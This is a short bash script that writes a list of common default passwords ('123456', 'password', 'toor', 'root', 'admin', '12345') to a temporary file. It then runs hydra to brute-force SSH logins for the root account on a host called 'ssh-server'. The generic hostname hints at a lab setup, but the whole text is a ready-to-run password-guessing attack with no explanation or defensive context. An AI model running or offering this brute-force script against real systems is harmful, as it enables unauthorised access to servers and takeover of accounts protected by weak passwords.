#!/bin/bash
echo -e "123456\npassword\ntoor\nroot\nadmin\n12345" > /tmp/passwords.txt
hydra -l root -P /tmp/passwords.txt ssh://ssh-server -t 4 -V
